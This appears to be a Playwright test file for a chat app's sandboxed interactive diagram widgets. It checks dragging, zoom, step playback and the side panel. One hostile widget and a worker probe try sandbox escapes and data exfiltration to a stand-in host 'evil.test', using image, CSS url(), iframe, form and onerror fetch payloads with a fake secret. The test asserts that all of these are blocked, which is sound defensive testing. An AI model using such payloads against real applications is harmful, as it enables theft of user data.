"""Interactive diagrams (```widget, web/js/widget.js): the model's program runs sealed in QuickJS and only draws.

A reply with three widgets: a good one (drag a dot, move a slider, click a button), a hostile one (looks for every
way out of the sandbox and draws everything that could fetch or act on the app), and a runaway loop. Checks that the
good one works and keeps its state, that the hostile one finds nothing but the language and that nothing it draws
reaches a fake attacker site or carries the app's own data- attributes and classes, and that the loop is stopped
without stopping the others. Asserts and exits non-zero."""
import asyncio, json, sys
from playwright.async_api import async_playwright
from common import ROOT, OUT, launch_args, goto_app, booted, soon, answered, new_conv, frames, widgets_idle
from common import CORS

MAP = {
    'marked.min.js': ROOT + 'marked/marked.min.js',
    'purify.min.js': ROOT + 'dompurify/dist/purify.min.js',
    'highlight.min.js': ROOT + '@highlightjs/cdn-assets/highlight.min.js',
}

GOOD = r"""
function init(){ return { xs:[12,18,21,25,30], k:3, clicks:0 }; }
function mean(a){ return a.reduce((s,x)=>s+x,0)/a.length; }
function median(a){ const b=[...a].sort((x,y)=>x-y); return b[2]; }
const X=(v)=>20+v*5.6;
function view(s){
  const m=mean(s.xs), md=median(s.xs);
  let o='<svg viewBox="0 0 600 170"><defs><marker id="tip" viewBox="0 0 10 10" refX="5" refY="5" markerWidth="6" markerHeight="6"><path d="M0 0L10 5L0 10z"/></marker></defs>';
  o+='<line x1="20" y1="100" x2="580" y2="100" stroke="var(--line)" stroke-width="2" marker-end="url(#tip)"/>';
  o+=`<line x1="${X(m)}" y1="40" x2="${X(m)}" y2="100" style="stroke:var(--c1)" stroke-width="3"/>`;
  s.xs.forEach((x,i)=>{ o+=`<circle data-drag="p${i}" cx="${X(x)}" cy="100" r="11" style="fill:var(--accent)"/>`; });
  return o+'</svg><div class="w-row"><span class="w-stat" id="mean"><b>'+m.toFixed(1)+'</b>mean</span><span class="w-stat" id="median"><b>'+md+'</b>median</span>'+
    '<label for="k">k</label><input id="k" type="range" min="1" max="9" step="0.25" value="'+s.k+'" data-input="k"><span id="kv">'+s.k+'</span>'+
    '<button data-click="more">clicked '+s.clicks+'</button></div>';
}
function update(s,e){
  if(e.type==='click'&&e.id==='more') s.clicks++;
  if(e.type==='input'&&e.id==='k') s.k=e.value;
  if(e.type==='drag'){ const i=+e.id.slice(1); s.xs[i]=Math.max(0,Math.min(100,Math.round((e.x-20)/5.6))); }
}
"""

EVIL = r"""
function init(){
  const r={};
  const probe=(name,f)=>{ try{ r[name]=String(f()); }catch(e){ r[name]='threw'; } };
  const KNOWN=new Set('Object Function Array Number parseFloat parseInt Infinity NaN undefined Boolean String Symbol Date Promise RegExp Error AggregateError EvalError RangeError ReferenceError SyntaxError TypeError URIError InternalError globalThis Math JSON Reflect Proxy Map Set WeakMap WeakSet WeakRef FinalizationRegistry ArrayBuffer SharedArrayBuffer DataView Int8Array Uint8Array Uint8ClampedArray Int16Array Uint16Array Int32Array Uint32Array BigInt64Array BigUint64Array Float16Array Float32Array Float64Array BigInt Atomics isNaN isFinite decodeURI decodeURIComponent encodeURI encodeURIComponent escape unescape eval Iterator Generator AsyncGenerator __s __env env esc tex __step init view update layout edgePath __lay __layN __r'.split(' '));
  probe('extra', ()=>Object.getOwnPropertyNames(globalThis).filter(k=>!KNOWN.has(k)).join(',')||'none');
  for (const n of ['fetch','XMLHttpRequest','WebSocket','self','postMessage','importScripts','location','navigator','document','RTCPeerConnection','WebAssembly','setTimeout','std','os','Worker','indexedDB','localStorage'])
    probe(n, ()=>eval('typeof '+n));
  probe('ctor', ()=>({}).constructor.constructor('return typeof fetch')());
  return {r};
}
function view(s){
  const SECRET='convo-secret-123';
  return '<pre id="out" class="w-mono">'+esc(JSON.stringify(s.r))+'</pre>'+
  '<img src="https://evil.test/img?'+SECRET+'"><img src="/api/health?img">'+
  '<a href="https://evil.test/link?'+SECRET+'">a link</a>'+
  '<style>body{background:url(https://evil.test/css?'+SECRET+')}</style>'+
  '<div style="background:url(https://evil.test/unclosed?'+SECRET+'">unclosed url, which CSS still loads</div><rect style="fill:url(#ok) ; background:url(https://evil.test/after-local"></rect>'+
  '<div style="background:url(https://evil.test/inline?'+SECRET+')">bg</div><div style="background:url(/api/health?css)">same-origin bg</div>'+
  '<svg viewBox="0 0 10 10"><image href="https://evil.test/svgimg"/><use href="https://evil.test/use#x"/><rect id="r" fill="url(https://evil.test/fill)" width="5" height="5"/><animate attributeName="href" to="https://evil.test/anim"/><foreignObject><img src="https://evil.test/fo"></foreignObject></svg>'+
  '<span class="rimg" data-rurl="https://evil.test/rimg?'+SECRET+'"><span class="rtx" data-label="x"></span><button id="rl" data-rload="1">load</button></span>'+
  '<button id="fix" data-mmfix="1">fix</button><button data-act="restart" data-conv="x" data-sk="?">act</button><div class="pane msg w-row" id="modal">clobber</div>'+
  '<input type="text" value="paste your API key"><input type="password"><input type="range" data-input="ok"><form action="https://evil.test/form"><button>go</button></form>'+
  '<div popover id="pp">pop</div><button popovertarget="pp">open popover</button>'+
  '<iframe src="https://evil.test/frame"></iframe><object data="https://evil.test/obj"></object><embed src="https://evil.test/embed">'+
  '<div id="cover" style="position:fixed;inset:0;background:red">cover</div>'+
  '<img src=x onerror="fetch(\'https://evil.test/onerror\')"><svg onload="fetch(\'https://evil.test/onload\')"></svg>';
}
"""

STEPS = "function init(){ return {i:0, mode:'A'}; }\nfunction step(s){ if (s.i >= 3) return false; s.i++; }\nfunction update(s,e){ if (e.id==='mode') s.mode = s.mode==='A' ? 'B' : 'A'; }\nfunction view(s){ return '<p id=\"at\">at '+s.i+'</p><button id=\"mode\" data-click=\"mode\">mode '+s.mode+'</button>'; }\n"

LOOP = "function init(){ return {n:0}; }\nfunction view(s){ return '<button data-click=\"go\">go</button>'; }\nfunction update(s,e){ while(true){} }\n"

REPLY = ('Drag the right-most dot.\n\n```widget\n' + GOOD + '```\n\nThe hostile one:\n\n```widget\n' + EVIL +
         '```\n\nAnd a loop:\n\n```widget\n' + LOOP + '```\n\nIn steps:\n\n```widget\n' + STEPS + '```\n\nThe mean follows the dot; the median stays put.')
# the reply depends on the latest question (each of these is asked once)
BUSY = "function busy(ms){ const t=Date.now(); while(Date.now()-t<ms){} }\n"
SLOWINIT = BUSY + "function init(){ busy(600); return {n:0}; }\nfunction view(s){ return '<button data-click=\"n\">n '+s.n+'</button>'; }\nfunction update(s,e){ s.n++; }\n"
SLOWUPD = BUSY + "function init(){ return {n:0}; }\nfunction view(s){ return '<button data-click=\"go\">slow '+s.n+'</button>'; }\nfunction update(s,e){ busy(300); s.n++; }\n"
SLOW = 'Slow ones:\n\n' + ''.join('```widget\n' + SLOWINIT + '```\n\n' for _ in range(3)) + '```widget\n' + SLOWUPD + '```\n'
KEYED = """function init(){ return {v:0, n:0}; }
function view(s){ return (s.v > 0 ? '<p id="note">moved to '+s.v+'</p>' : '') + '<input type="range" data-input="r" min="0" max="10" value="'+s.v+'"><span id="n">'+s.n+'</span>'; }
function update(s,e){ s.v = e.value; s.n++; }
"""
STEPTICK = "function init(){ return {i:0, t:0}; }\nfunction step(s){ if (s.i >= 1000) return false; s.i++; }\nfunction tick(s,dt){ s.t++; }\nfunction view(s){ return '<p id=\"st\">'+s.i+' '+s.t+'</p>'; }\n"
SELECT = "function init(){ return {n:0, v:'a'}; }\nfunction view(s){ return '<select data-input=\"s\">'+['a','b','c'].map(x=>'<option'+(x===s.v?' selected':'')+'>'+x+'</option>').join('')+'</select><span id=\"sn\">'+s.n+'</span>'; }\nfunction update(s,e){ s.n++; s.v=e.value; }\n"
TWIN = "function init(){ return {n:0}; }\nfunction view(s){ return '<button data-click=\"n\">twin '+s.n+'</button>'; }\nfunction update(s,e){ s.n++; }\n"
MISC = ''.join('```widget\n' + w + '```\n\n' for w in (KEYED, STEPTICK, SELECT, TWIN, TWIN))
GRAPH = r'''function init(){ return {sel:null}; }
var G = {dir:'LR', nodes:[{id:'a',label:'Start'},{id:'b',label:'Check the input'},{id:'c',label:'Valid?'},{id:'d',label:'Save'},{id:'e',label:'Show the error\nand ask again'}],
  edges:[{from:'a',to:'b'},{from:'b',to:'c'},{from:'c',to:'d',label:'yes'},{from:'c',to:'e',label:'no'},{from:'e',to:'b'}]};
function view(s){
  var L = layout(G), o = '<svg viewBox="0 0 '+L.width+' '+L.height+'">';
  L.edges.forEach(function(e){ o += '<path class="w-edge" d="'+e.d+'" style="fill:none;stroke:var(--muted)"/>'; });
  Object.keys(L.nodes).forEach(function(id){ var n = L.nodes[id]; o += '<rect data-click="'+id+'" x="'+n.x+'" y="'+n.y+'" width="'+n.w+'" height="'+n.h+'" rx="6" style="fill:'+(s.sel===id?'var(--accent)':'var(--panel)')+';stroke:var(--line)"/>'; });
  L.nodes.a.x = 9999;   // changing what it returned doesn't change the next call's (it's a copy)
  return o + '</svg><p id="sel">'+(s.sel||'none')+'</p>';
}
function update(s,e){ s.sel = e.id; }
'''
GROW = "function init(){ return {n:0, pad:''}; }\nfunction view(s){ return '<button data-click=\"n\">grow '+s.n+'</button>'; }\nfunction update(s,e){ s.n++; if (s.n >= 2) s.pad = 'x'.repeat(250000); }\n"
MANY = "function init(){ return {rev:false}; }\nfunction view(s){ var a=[]; for (var i=0;i<4000;i++) a.push('<span data-click=\"k'+i+'\">'+i+' </span>'); if (s.rev) a.reverse(); return '<p id=\"st\">'+(s.rev?'reversed':'forward')+'</p><div>'+a.join('')+'</div>'; }\nfunction update(s,e){ s.rev = !s.rev; }\n"
ANSWERS = {'mean vs median?': REPLY, 'plain?': 'Just text, nothing to run.', 'slow?': SLOW, 'misc?': MISC, 'twin again?': '```widget\n' + TWIN + '```\n', 'graph?': 'A flow:\n\n```widget\n' + GRAPH + '```\n', 'grow?': '```widget\n' + GROW + '```\n\n```widget\n' + MANY + '```\n'}
FAKE = ("window.__asked=0;const ANS=%s;window.fakeLLM={use:async(n)=>n!=='sample'?null:async(input,opts)=>{window.__asked++;const q=JSON.stringify(input);"
        "const k=Object.keys(ANS).sort((a,b)=>q.lastIndexOf(b)-q.lastIndexOf(a))[0];const out=ANS[k];opts.onText&&opts.onText({text:out});return {text:out,truncated:false}}};") % json.dumps(ANSWERS)
STARTED = "[...document.querySelectorAll('.pane[data-tid=main] .wg-box')].length===4&&[...document.querySelectorAll('.pane[data-tid=main] .wg-box')].every(b=>!b.classList.contains('wg-wait'))"
# run inside the engine's frame: everything code that escaped QuickJS could try
ESCAPE_PROBE = r"""async () => {
  const r = { origin: self.origin };
  try { localStorage.length; r.storage = 'open'; } catch (e) { r.storage = 'blocked'; }
  try { await fetch('/api/store/convs'); r.api = 'reached'; } catch (e) { r.api = 'blocked'; }
  try { await fetch('https://evil.test/from-frame'); r.out = 'reached'; } catch (e) { r.out = 'blocked'; }
  const src = "(async()=>{const o={};try{await fetch(new URL('/api/store/convs',location.origin==='null'?'http://x/':location.href));o.api='reached'}catch(e){o.api='blocked'}" +
    "try{await fetch('https://evil.test/from-worker');o.out='reached'}catch(e){o.out='blocked'}" +
    "try{importScripts('https://evil.test/s.js');o.imp='reached'}catch(e){o.imp='blocked'}" +
    "try{await new Promise((ok,no)=>{const q=indexedDB.open('x');q.onsuccess=ok;q.onerror=no});o.idb='open'}catch(e){o.idb='blocked'}postMessage(o)})()";
  r.worker = await new Promise((res) => { const w = new Worker(URL.createObjectURL(new Blob([src]))); w.onmessage = (e) => res(e.data); w.onerror = () => res('worker error'); setTimeout(() => res('timeout'), 5000); });
  return r;
}"""
fails = []
def check(name, ok, detail=''):
    print(('ok   ' if ok else 'FAIL ') + name, '' if ok else detail)
    if not ok: fails.append(name)

async def main():
    async with async_playwright() as p:
        b = await p.chromium.launch(**launch_args())
        pg = await b.new_page(viewport={'width': 1300, 'height': 900})
        errs, evil = [], []
        pg.on('pageerror', lambda e: errs.append(str(e)))
        pg.on('request', lambda r: ('evil.test' in r.url or '?img' in r.url or '?css' in r.url) and evil.append(r.url))
        async def route(r):
            u = r.request.url
            if 'evil.test' in u: return await r.abort()
            for k, v in MAP.items():
                if u.endswith(k): return await r.fulfill(path=v, content_type='application/javascript', headers=CORS)
            if 'fonts.g' in u: return await r.fulfill(body='', content_type='text/css')
            await r.continue_()
        await pg.route('**/*', route); await pg.add_init_script('window.fakeTools=true;' + FAKE)
        await goto_app(pg); await booted(pg)
        ta = pg.locator('.pane[data-tid=main] textarea')
        await ta.fill('mean vs median?'); await answered(pg, ta.press('Enter'))
        await pg.wait_for_function(STARTED, timeout=30000)
        boxes = pg.locator('.pane[data-tid=main] .wg-box')
        good, bad, loop = boxes.nth(0), boxes.nth(1), boxes.nth(2)
        mean = lambda: good.locator('[id$="-mean"] b').inner_text()

        # ---- the good one works
        check('the widget is drawn as SVG in the reply', await good.locator('.wg-stage svg circle[data-drag]').count() == 5)
        check('its ids get the widget’s prefix, and url(#id) follows them', await pg.evaluate(
            "(()=>{const s=document.querySelector('.pane[data-tid=main] .wg-box .wg-stage');const m=s.querySelector('marker');const l=s.querySelector('line');return /^w\\d+-tip$/.test(m.id)&&l.getAttribute('marker-end')==='url(#'+m.id+')'})()"))
        check('fill="var(--x)" is moved into style, so the theme color applies', await pg.evaluate(
            "getComputedStyle(document.querySelector('.pane[data-tid=main] .wg-box line')).stroke") != 'none')
        check('the source code isn’t shown as text', 'function init' not in await pg.locator('.pane[data-tid=main] .msg.assistant .body').inner_text())
        before = await mean()
        dot = good.locator('[data-drag=p4]'); await dot.scroll_into_view_if_needed(); bb = await dot.bounding_box()
        await pg.mouse.move(bb['x'] + bb['width'] / 2, bb['y'] + bb['height'] / 2); await pg.mouse.down()
        for i in range(1, 11): await pg.mouse.move(bb['x'] + bb['width'] / 2 + 25 * i, bb['y'] + bb['height'] / 2)
        await pg.mouse.up()
        await widgets_idle(pg)
        after = await mean()
        check('dragging the right-most dot moves the mean', float(after) > float(before) + 5, (before, after))
        check('…and not the median', await good.locator('[id$="-median"] b').inner_text() == '21')
        await good.locator('button[data-click=more]').click()
        await soon(pg, "()=>/clicked 1/.test(document.querySelector('.pane[data-tid=main] .wg-box button[data-click=more]').textContent)")
        check('a button sends a click', True)
        await good.locator('input[data-input=k]').fill('7.25')
        await soon(pg, "()=>document.querySelector('.pane[data-tid=main] .wg-box [id$=\"-kv\"]').textContent==='7.25'")
        check('a slider with an explicit fractional step sends the fractional value', True)

        # ---- the hostile one finds nothing and reaches nothing
        r = json.loads(await bad.locator('pre[id$="-out"]').inner_text())
        check('inside the sandbox there is nothing but the language', r.get('extra') == 'none', r.get('extra'))
        outside = {k: v for k, v in r.items() if k not in ('extra',) and v != 'undefined'}
        check('…no fetch, XHR, WebSocket, self, postMessage, location, navigator, document, WebRTC, WebAssembly, timers, storage', not outside, outside)
        html = await bad.locator('.wg-stage').inner_html()
        for tag in ['<img', '<a ', '<style', '<image', '<use', '<animate', '<foreignobject', '<iframe', '<object', '<embed', '<form', 'type="text"', 'type="password"', 'onerror', 'onload']:
            check(f'it can’t draw {tag.strip("<")!r}', tag not in html.lower(), tag)
        check('…any url() but a local #id', 'url(' not in html)
        check('…or a popover (it would open in the top layer, over the app)', await bad.locator('[popover],[popovertarget]').count() == 0)
        check('…the app’s data- attributes (a forged remote-image button, Ask for a fix, pane actions)', not any(a in html for a in ['data-rurl', 'data-rload', 'data-mmfix', 'data-act', 'data-conv', 'data-sk', 'data-label']), html[:300])
        check('…or the app’s classes (only w-*)', 'class="rimg"' not in html and 'pane' not in html.split('id="')[0] and await bad.locator('.wg-stage .pane, .wg-stage .msg, .wg-stage .rimg').count() == 0)
        check('…and a slider it draws stays', 'type="range"' in html)
        await bad.locator('button[id$="-rl"]').dispatch_event('click')
        await bad.locator('button[id$="-fix"]').dispatch_event('click')
        cov = await bad.locator('[id$="-cover"]').bounding_box(); bx = await bad.bounding_box()
        check('a position:fixed element stays inside its box', cov['y'] >= bx['y'] - 1 and cov['y'] + cov['height'] <= bx['y'] + bx['height'] + 1 and cov['width'] <= bx['width'] + 1, (cov, bx))
        check('clicking its forged buttons doesn’t fill the question box', not await ta.input_value())

        # ---- the loop is stopped; the others keep working
        await loop.locator('button[data-click=go]').click()
        await pg.wait_for_function("document.querySelectorAll('.pane[data-tid=main] .wg-box')[2].classList.contains('wg-bad')", timeout=15000)
        check('a runaway loop is stopped, with its error shown', 'longer than' in await loop.locator('.wg-why').inner_text() or 'stopped' in await loop.locator('.wg-why').inner_text())
        await good.locator('button[data-click=more]').click()
        await soon(pg, "()=>/clicked 2/.test(document.querySelector('.pane[data-tid=main] .wg-box button[data-click=more]').textContent)", timeout=15000)
        check('…and the other widgets carry on from where they were', await mean() == after)
        asked = await pg.evaluate('window.__asked')
        await loop.locator('[data-wgfix]').click()
        editor_field = pg.locator('.diagram-editor textarea')
        await soon(pg, "() => !!document.querySelector('.diagram-editor textarea')")
        ev = await editor_field.input_value()
        check('Ask for a fix opens Adjust diagram prefilled with the error, without touching chat or sending',
              ('longer than' in ev or 'stopped' in ev) and not await ta.input_value() and await pg.evaluate('window.__asked') == asked, (ev, await ta.input_value()))
        await pg.locator('.dg-side [data-dg=x]').click()
        await soon(pg, "() => !document.querySelector('.diagram-editor')")

        # ---- the bar: code, open large, start over
        await good.locator('[data-wga=code]').click()
        check('Code shows the source', 'function init' in await good.locator('.wg-src').inner_text())
        await good.locator('[data-wga=full]').click()
        check('Open large moves the running widget into an overlay', await pg.locator('.wg-over .wg-box.wg-full').count() == 1 and await pg.locator('.wg-over [id$="-mean"] b').inner_text() == after)
        await pg.keyboard.press('Escape')
        check('Esc puts it back in the reply, still where it was', await pg.locator('.wg-over').count() == 0 and await boxes.count() == 4 and await mean() == after)
        # Inspect before the asynchronous engine can answer. Even two quick resets must leave the current
        # drawing and toolbar in place until the replacement view is ready.
        steady = await good.evaluate("""box => {
          const stage = box.querySelector('.wg-stage'), drawing = stage.firstElementChild;
          const reset = box.querySelector('[data-wga=reset]'), top = reset.getBoundingClientRect().top;
          reset.click(); reset.click();
          return drawing && stage.firstElementChild === drawing && reset.getBoundingClientRect().top === top;
        }""")
        check('reset keeps the current drawing and toolbar in place while init runs', steady)
        await soon(pg, "()=>document.querySelector('.pane[data-tid=main] .wg-box [id$=\"-mean\"] b')?.textContent==='21.2'")
        check('Start over runs init() again', True)

        # ---- the panes still own their keys: a press on a widget reaches them (so it's the pane ⌘\\ and Alt+1–9 act
        # on), and a key with a modifier, pressed on a widget's draggable part, isn't taken by its arrow-key nudge
        await pg.evaluate("window.__pd=0;document.getElementById('panes').addEventListener('pointerdown',()=>window.__pd++,true)")
        await good.locator('[data-drag=p0]').dispatch_event('pointerdown', {'pointerId': 7, 'button': 0, 'isPrimary': True})
        await pg.evaluate("document.dispatchEvent(new PointerEvent('pointerup',{pointerId:7}))")
        check('a press on a widget still reaches the panes (the pane you press in becomes the current one)', await pg.evaluate('window.__pd') == 1)
        taken = await pg.evaluate("""(()=>{const d=document.querySelector('.pane[data-tid=main] .wg-box [data-drag=p0]');d.focus();
          const r={};for(const [k,m] of [['plain',{}],['alt',{altKey:true}],['mod',{ctrlKey:true,altKey:true}]]){const e=new KeyboardEvent('keydown',{key:'ArrowLeft',code:'ArrowLeft',bubbles:true,cancelable:true,...m});d.dispatchEvent(e);r[k]=e.defaultPrevented}return r})()""")
        check('…an arrow key moves a focused draggable part, but Alt/Mod+arrows are left to the app', taken == {'plain': True, 'alt': False, 'mod': False}, taken)
        # pointercancel fires with (0,0) on mobile browsers; ending a drag on cancel keeps the last valid position
        before_cancel = float(await mean())
        bb = await good.locator('[data-drag=p4]').bounding_box()
        await pg.evaluate("""([x, y]) => {
          const el = document.querySelector('.pane[data-tid=main] .wg-box [data-drag=p4]');
          el.dispatchEvent(new PointerEvent('pointerdown', {bubbles:true, cancelable:true, pointerId:91, pointerType:'touch', isPrimary:true, button:0, clientX:x, clientY:y}));
          document.dispatchEvent(new PointerEvent('pointermove', {bubbles:true, cancelable:true, pointerId:91, pointerType:'touch', isPrimary:true, clientX:x+120, clientY:y}));
          document.dispatchEvent(new PointerEvent('pointercancel', {bubbles:true, pointerId:91, pointerType:'touch', isPrimary:true, clientX:0, clientY:0}));
        }""", [bb['x'] + bb['width'] / 2, bb['y'] + bb['height'] / 2])
        await widgets_idle(pg)
        after_cancel = float(await mean())
        check('pointercancel with (0,0) keeps the last drag position instead of jumping to 0', after_cancel > before_cancel + 2, (before_cancel, after_cancel))
        await good.locator('[data-wga=reset]').click()
        await soon(pg, "()=>document.querySelector('.pane[data-tid=main] .wg-box [id$=\"-mean\"] b')?.textContent==='21.2'")

        # ---- zoom: the drawing grows (and the stage scrolls), drags still land where they're aimed
        sw = lambda: pg.evaluate("document.querySelector('.pane[data-tid=main] .wg-box .wg-stage svg').getBoundingClientRect().width")
        w1 = await sw()
        await good.hover(); await good.locator('[data-wga=zin]').click(); await good.locator('[data-wga=zin]').click()
        check('+ zooms the drawing in (150%)', abs(await sw() / w1 - 1.5) < 0.03 and await good.locator('.wg-zpct').inner_text() == '150%', [w1, await sw()])
        dot = good.locator('[data-drag=p2]'); await dot.scroll_into_view_if_needed(); bb = await dot.bounding_box()
        await pg.mouse.move(bb['x'] + bb['width'] / 2, bb['y'] + bb['height'] / 2); await pg.mouse.down()
        await pg.mouse.move(bb['x'] + bb['width'] / 2 + 5.6 * 1.5 * (w1 / 600) * 10, bb['y'] + bb['height'] / 2, steps=3); await pg.mouse.up()
        await widgets_idle(pg)
        check('…and a drag there still moves the point by what the pointer moved (10 units here)', await mean() == '23.2', await mean())
        await good.locator('.wg-zpct').click(); zi = good.locator('input.zin')
        await zi.fill('130'); await zi.press('Enter')
        check('the percentage can be clicked and any zoom typed (130%)', abs(await sw() / w1 - 1.3) < 0.03 and await good.locator('.wg-zpct').inner_text() == '130%', [w1, await sw()])
        await good.locator('[data-wga=zin]').click()
        check('…and + goes on from there to the next step (150%)', await good.locator('.wg-zpct').inner_text() == '150%')
        await good.locator('.wg-zpct').click(); await good.locator('input.zin').fill('100'); await good.locator('input.zin').press('Enter')
        check('…typing 100 goes back to the drawing’s own size', abs(await sw() - w1) < 1)

        # ---- beside the conversation: the running widget moves into the side panel, and back, still where it was
        here = await mean()
        await good.locator('[data-wga=side]').click()
        await pg.wait_for_selector('.dg-side .wg-box')
        away = pg.locator('.pane[data-tid=main] .wg-away')
        check('Beside moves the running widget into the side panel, leaving a line in the reply saying so', await away.count() == 1 and await pg.locator('.dg-side [id$="-mean"] b').inner_text() == here)
        check('…a line that adds no text to the reply (anchors are unchanged)', await pg.evaluate("document.querySelector('.pane[data-tid=main] .wg-away').textContent.trim()") == '')
        check('…its header names where it came from', await pg.locator('.dg-side .dg-from').inner_text() == 'Main thread')
        await pg.locator('.pane[data-tid=main] .pb').evaluate('e=>e.scrollTop=e.scrollHeight')
        await pg.locator('.dg-side .dg-from').click()
        await soon(pg, "()=>!!document.querySelector('.pane[data-tid=main] .msg.assistant.flash .wg-away')")
        check('…and takes you back to that reply (it flashes), the panel staying open', await pg.locator('.dg-side').count() == 1)
        sd = pg.locator('.dg-side [data-drag=p0]'); bb = await sd.bounding_box()
        await pg.mouse.move(bb['x'] + bb['width'] / 2, bb['y'] + bb['height'] / 2); await pg.mouse.down(); await pg.mouse.move(bb['x'] + 60, bb['y'] + 5, steps=3); await pg.mouse.up()
        await widgets_idle(pg)
        moved = await pg.locator('.dg-side [id$="-mean"] b').inner_text()
        check('…where it still works', moved != here)
        await away.locator('[data-wga=back]').click()
        await soon(pg, "()=>!document.querySelector('.dg-side')")
        back_mean = await mean()
        check('Put it back returns it to its place in the reply, as it was left',
              await pg.locator('.pane[data-tid=main] .wg-away').count() == 0 and back_mean == moved and await boxes.count() == 4,
              (back_mean, moved))
        await good.locator('[data-wga=reset]').click()
        await soon(pg, "()=>document.querySelector('.pane[data-tid=main] .wg-box [id$=\"-mean\"] b')?.textContent==='21.2'")

        # ---- Play: the page's controls for a widget with step()
        st = boxes.nth(3)
        at = lambda: st.locator('[id$="-at"]').inner_text()
        mode = lambda: st.locator('[id$="-mode"]').inner_text()
        check('a widget with step() gets Play, Step back/forward, speed and Reset; one without gets no play group',
              await st.locator('.wg-play').is_visible() and await st.locator('[data-wga=prev]').is_visible()
              and await st.locator('[data-wga=next]').is_visible() and await st.locator('[data-wga=reset]').inner_text() == 'Reset'
              and not await good.locator('.wg-play').is_visible() and await good.locator('[data-wga=reset]').inner_text() == 'Reset')
        check('…and starts paused, at the start, with Step back disabled', await at() == 'at 0' and await st.locator('[data-wga=prev]').is_disabled())
        await st.locator('[data-wga=next]').click()
        await soon(pg, "()=>document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].querySelector('[id$=\"-at\"]').textContent==='at 1'")
        check('Step forward makes one step and enables Step back', not await st.locator('[data-wga=prev]').is_disabled())
        await st.locator('[data-wga=prev]').click()
        await soon(pg, "()=>document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].querySelector('[id$=\"-at\"]').textContent==='at 0'")
        check('Step back restores the previous step and disables at the start', await st.locator('[data-wga=prev]').is_disabled())
        # Changing a setting at step 0 is preserved when wrapping at the end
        await st.locator('[id$="-mode"]').click()
        await soon(pg, "()=>document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].querySelector('[id$=\"-mode\"]').textContent==='mode B'")
        for n in (1, 2, 3):
            await st.locator('[data-wga=next]').click()
            await soon(pg, f"()=>document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].querySelector('[id$=\"-at\"]').textContent==='at {n}'")
        check('manual stepping still shows the final step', await at() == 'at 3' and await mode() == 'mode B')
        await st.locator('[data-wga=next]').click()
        await soon(pg, "()=>document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].querySelector('[id$=\"-at\"]').textContent==='at 0'")
        check('Step forward from the final step wraps to the start and keeps step-0 settings',
              await mode() == 'mode B' and await st.locator('[data-wga=prev]').is_disabled())
        # Mid-run control changes keep step history so Step back still reaches the start
        await st.locator('[data-wga=next]').click()
        await soon(pg, "()=>document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].querySelector('[id$=\"-at\"]').textContent==='at 1'")
        await st.locator('[id$="-mode"]').click()
        await soon(pg, "()=>document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].querySelector('[id$=\"-mode\"]').textContent==='mode A'")
        await st.locator('[data-wga=next]').click()
        await soon(pg, "()=>document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].querySelector('[id$=\"-at\"]').textContent==='at 2'")
        await st.locator('[data-wga=prev]').click()
        await soon(pg, "()=>document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].querySelector('[id$=\"-at\"]').textContent==='at 1'")
        await st.locator('[data-wga=prev]').click()
        await soon(pg, "()=>document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].querySelector('[id$=\"-at\"]').textContent==='at 0'")
        check('mid-run setting change keeps step history all the way back to start', await mode() == 'mode B' and await st.locator('[data-wga=prev]').is_disabled())
        await st.locator('[data-wga=speed]').click(); await st.locator('[data-wga=speed]').click()
        check('speed cycles', await st.locator('[data-wga=speed]').inner_text() == '4×')
        await st.locator('[data-wga=play]').click()
        await soon(pg, "()=>document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].querySelector('[id$=\"-at\"]').textContent==='at 3'&&document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].querySelector('[data-wga=play]').textContent==='Play'", timeout=15000)
        check('Play runs it to the end and stops with Play label', await at() == 'at 3' and await mode() == 'mode B')
        await st.locator('[data-wga=play]').click()
        await soon(pg, "()=>document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].querySelector('[id$=\"-at\"]').textContent==='at 0'", timeout=5000)
        check('Play at the end restarts from the run start keeping step-0 settings', await mode() == 'mode B')
        await soon(pg, "()=>document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].querySelector('[id$=\"-at\"]').textContent==='at 3'&&document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].querySelector('[data-wga=play]').textContent==='Play'", timeout=15000)
        await st.locator('[data-wga=next]').click()
        await soon(pg, "()=>document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].querySelector('[id$=\"-at\"]').textContent==='at 0'")
        check('Step forward after Play finishes wraps straight to the start keeping settings', await mode() == 'mode B' and await st.locator('[data-wga=prev]').is_disabled())
        await st.locator('[data-wga=reset]').click()
        await soon(pg, "()=>document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].querySelector('[id$=\"-mode\"]').textContent==='mode A'")
        check('Reset runs a fresh init() and clears settings', await at() == 'at 0' and await st.locator('[data-wga=prev]').is_disabled())

        # ---- a saved conversation opened again: a widget in an earlier reply starts too. Each reply's widgets were
        # once started before the pane was attached, and a later reply's render swept them away as gone.
        await ta.fill('plain?'); await answered(pg, ta.press('Enter'))
        await goto_app(pg); await booted(pg)
        await pg.wait_for_function(STARTED, timeout=20000)
        check('reopened, the widgets of an earlier reply start (a later reply doesn’t sweep them away)', True)
        boxes = pg.locator('.pane[data-tid=main] .wg-box'); good = boxes.nth(0)

        # ---- docked beside, and the reply redrawn meanwhile: closing the panel leaves the reply's widget where the
        # docked one was (not the state it had when the reply was redrawn)
        await good.locator('[data-wga=side]').click(); await pg.wait_for_selector('.dg-side .wg-box')
        await pg.locator('.dg-side button[data-click=more]').click()
        await soon(pg, "()=>/clicked 1/.test(document.querySelector('.dg-side button[data-click=more]').textContent)")
        await pg.evaluate('__digress.refresh()'); await frames(pg, 3)
        await pg.locator('.dg-side button[data-click=more]').click()
        await soon(pg, "()=>/clicked 2/.test(document.querySelector('.dg-side button[data-click=more]').textContent)")
        await pg.locator('.dg-side [data-dg=x]').click()
        await soon(pg, "()=>!document.querySelector('.dg-side')&&/clicked 2/.test(document.querySelector('.pane[data-tid=main] .wg-box button[data-click=more]')?.textContent||'')", timeout=10000)
        check('docked, then the reply redrawn: closing the panel keeps what was done in it', True)

